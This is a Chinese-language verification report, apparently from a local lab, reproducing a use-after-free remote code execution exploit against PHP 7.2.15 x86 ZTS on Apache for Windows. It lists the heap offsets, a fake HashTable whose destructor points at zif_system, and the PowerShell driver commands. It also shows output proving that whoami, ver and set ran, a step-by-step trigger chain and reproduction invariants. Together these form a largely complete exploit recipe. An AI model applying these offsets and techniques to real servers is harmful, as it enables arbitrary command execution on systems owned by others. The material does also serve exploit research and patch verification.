# VERIFICATION — PHP 7.2.15 x86 ZTS 本地 RCE 复现

- 日期：2026-12-14（Asia/Shanghai）
- 主机：Windows 10.0.26300 x64（WoW64）
- Web：Apache 2.4.66 Win32 VC15，`ThreadsPerChild 1`，`Listen 127.0.0.1:8080`
- PHP：7.2.15 x86 ZTS（`php7ts.dll`，`ImageBase=0x72B50000`）
- 入口：`http://127.0.0.1:8080/cons/trig.php`（`session_start()`）
- 限制：全局 `memory_limit=4M`；`/cons` 覆盖为 `8M`

## 0. 工件

| 角色 | 路径 | SHA256 |
|---|---|---|
| MODIFIED_FILE | `poc/s3g.ps1` | `BAF58AE63A6F1CD725F3DBD62EFA23C276CEC0E4D59C2FA7CBA9FEBC66CDA929` |
| ORIGINAL（改动前） | `poc/s3g.pre.ps1` | `9DB4786E3CD641D442A174D60F54E1B99D3A1B4952F8BF656646E44C7B8DCE85` |
| DIFF_FILE | `poc/s3g.diff.txt` | `5056B4C98C8ECEAEC926B026A520BAF516D5EA28FB5D598E4509CC56EB07CB20` |
| VERIFICATION | `evidence/VERIFICATION.md` | 本文件 |
| ROLLBACK | `ROLLBACK.sh` | 从 `poc/s3g.pre.ps1` 还原 `poc/s3g.ps1` |
| CARRIER 样本 | `evidence/carrier-175B.bin` | `460BB83AAEEF60A185CA025321F8E46B1C8C523103E619D7254646EECBD2185E` |

利用坐标（运行时从调试器日志解析，不写死）：

```text
E8  = chunk + 0x969a8        # 悬垂 PS(http_session_vars)
S   = E8 - 0x98 = chunk + 0x96910
ZIF = php7ts base + 0x1C9050 # zif_system
```

## 1. BASELINE

### 1.1 预改动脉荷（实际运行记录）

命令：

```powershell
pwsh -NoProfile -File .\s3f.ps1 -Out s3fb -N 4000 -VLen 175 -DbgSecs 30
```

输入：producer（1001 个 filler → `session.name` 字段 → `PHP_SESSION_UPLOAD_PROGRESS`
→ 小文件段 → 7,300,000 B 的 `big`）+ consumer 4000 × 175 B，伪引用值 `0x41414141`。

字面输出：

```text
EXC code=0xc0000005 addr=0x72b60e7b eip=php7ts+0x10e7b ... info1=0x41414141
T_ABSENT
```

退出状态：驱动 `0`；worker `3221225477`（`0xC0000005`）。

结果：`_zval_dtor_func` 在 `add dword ptr [ecx],-1` 处解引用 `0x41414141`，
不产生命令输出，`replica\t` 不存在。

### 1.2 仓库内静态基线检查（本次执行）

命令：

```powershell
$pre = Get-Content .\poc\s3g.pre.ps1 -Raw
$isBase = ($pre -match '\$S=0x41414141') -and ($pre -notmatch '0x1C9050') -and ($pre -notmatch '96910')
"BASELINE pre_sha256=$((Get-FileHash .\poc\s3g.pre.ps1 -Algorithm SHA256).Hash)"
"BASELINE has_fake_system=$([bool]($pre -match '0x1C9050')) has_S96910=$([bool]($pre -match '96910')) val4141=$([bool]($pre -match '\$S=0x41414141'))"
if($isBase){ "BASELINE CHECK OK: pre-change driver has no fake HashTable path"; exit 0 } else { "BASELINE CHECK BAD"; exit 1 }
```

字面输出：

```text
BASELINE pre_sha256=9DB4786E3CD641D442A174D60F54E1B99D3A1B4952F8BF656646E44C7B8DCE85
BASELINE has_fake_system=False has_S96910=False val4141=True
BASELINE CHECK OK: pre-change driver has no fake HashTable path
```

退出状态：`0`。结果：确认基线驱动不含伪造 HashTable / `zif_system` 路径。

## 2. MODIFIED

### 2.1 离线载荷校验（本次执行）

命令：

```powershell
pwsh -NoProfile -File .\poc\verify_layout.ps1
```

字面输出：

```text
LAYOUT OK file=...\evidence\carrier-175B.bin len=175 S=0x04096910 pDestructor=0x72D19050 cmdLen=18
```

退出状态：`0`。输入：`evidence/carrier-175B.bin`（175 B，按 `chunk=0x04000000` 生成）。
结果：`zend_reference`、`HashTable`、`execute_data`、`zend_string` 的每个被解引用字段均匹配。

### 2.2 实际利用（连续 5 次）

每次命令均为：

```powershell
pwsh -NoProfile -File .\s3g.ps1 -Out s3gN -N 4000 -VLen 175 -DbgSecs 35..40
```

第 1 次字面输出（`-Cmd 'cmd /c whoami>..\t'`）：

```text
LAYOUT chunk=0x04000000 E8=0x040969A8 S=0x04096910 ZIF=0x72D19050 cmdLen=18
E8mem=010000000a000000106909040000000007140000000000000100000006000000
PANIC#1 ret=php7ts+0x11286
=== SHELL MARKER ...\replica\t ===
desktop-0nca0io\eq59
```

第 2 次字面输出（`-Cmd 'cmd /c ver>..\v'`）：

```text
LAYOUT chunk=0x03C00000 E8=0x03C969A8 S=0x03C96910 ZIF=0x72D19050 cmdLen=15
PANIC#1 ret=php7ts+0x11286
=== SHELL MARKER ...\replica\v ===
Microsoft Windows [版本 10.0.26300.10251]
```

汇总：

| # | `main_chunk` | 命令 | 结果 |
|---|---|---|---|
| 1 | `0x04000000` | `whoami` | `desktop-0nca0io\eq59` |
| 2 | `0x03C00000` | `ver` | `Microsoft Windows [版本 10.0.26300.10251]` |
| 3 | `0x03600000` | `whoami` | `desktop-0nca0io\eq59` |
| 4 | `0x03E00000` | `set` | 8342 B 环境变量 |
| 5 | `0x03E00000` | `whoami` | `desktop-0nca0io\eq59` |

退出状态：驱动 `0`；worker 在执行完命令后因 `zend_mm_heap corrupted`
（`php7ts+0x11286`）以 `1` 退出。

结果：5/5 成功。`chunk` 在 `0x03600000..0x04000000` 间变化仍命中，
`E8 = chunk+0x969a8`、page 150、`bin=13`、`ZIF=base+0x1C9050` 保持不变。

### 2.3 触发链（实测）

```text
zend_reference_destroy            ref @ S+0x98
  zval_ptr_dtor(array)            rc @ S: 1 -> 0
    zend_array_destroy(S)
      zend_hash_destroy(S)        flags=0x10, nNumUsed==nNumOfElements==1
        pDestructor(&bucket.val)  = zif_system(S+0x30)
          php_exec_ex(ED=S+0x30, rv, 1)
            arg1 @ ED+0x30 -> zend_string @ S+0x70 -> data @ S+0x80
              VCWD_POPEN("cmd /c ...")
```

## 3. ROLLBACK

命令（真实文件不动，目标为 `gtmp/r4` 的副本）：

```bash
bash -lc 'cd /mnt/c/.../php2shell-php7215-lab && ./ROLLBACK.sh /mnt/c/.../gtmp/r4/s3g.ps1'
```

字面输出：

```text
9db4786e3cd641d442a174d60f54e1b99d3a1b4952f8bf656646e44c7b8dce85  /mnt/c/.../gtmp/r4/s3g.ps1
ROLLBACK OK: s3g.ps1 restored from s3g.pre.ps1
```

退出状态：`0`。

前后哈希：

```text
before = BAF58AE63A6F1CD725F3DBD62EFA23C276CEC0E4D59C2FA7CBA9FEBC66CDA929
after  = 9DB4786E3CD641D442A174D60F54E1B99D3A1B4952F8BF656646E44C7B8DCE85  (== s3g.pre.ps1)
live   = BAF58AE63A6F1CD725F3DBD62EFA23C276CEC0E4D59C2FA7CBA9FEBC66CDA929  (MODIFIED，保持改动)
```

恢复后的行为：副本回到基线驱动，重新满足 1.2 的检查（无 `0x1C9050`、无 `96910`、
`$S=0x41414141`），即回到“解引用 0x41414141、无命令执行”的基线状态。

## 4. 复现命令汇总

```powershell
pwsh -NoProfile -File .\poc\restart_apache2.ps1
pwsh -NoProfile -File .\poc\verify_layout.ps1
pwsh -NoProfile -File .\poc\s3g.ps1 -Out s3g -N 4000 -VLen 175 -DbgSecs 40
Get-Content ..\replica\t
```

复现不变量：`E8=chunk+0x969a8`、`S=E8-0x98`、page 150、192 B（bin 13）、
1001 个 filler、4000 × 175 B、命令 ≤23 B。

## 5. 备注

- `evidence/carrier-175B.bin` 是静态样本（`chunk=0x04000000`），字段已由
  `poc/verify_layout.ps1` 校验；实际利用时由 `s3g.ps1` 按现场 `chunk/base` 重新生成。
- 基线记录中的 `php.ini` 曾使用 3M 限制；当前实验配置为全局 4M、`/cons` 8M，
  5/5 运行均在当前配置下完成。
- 命令执行后 worker 必然崩溃，这是释放内部指针的副作用；`popen` 已同步完成，
  副作用（写文件）不会丢失。
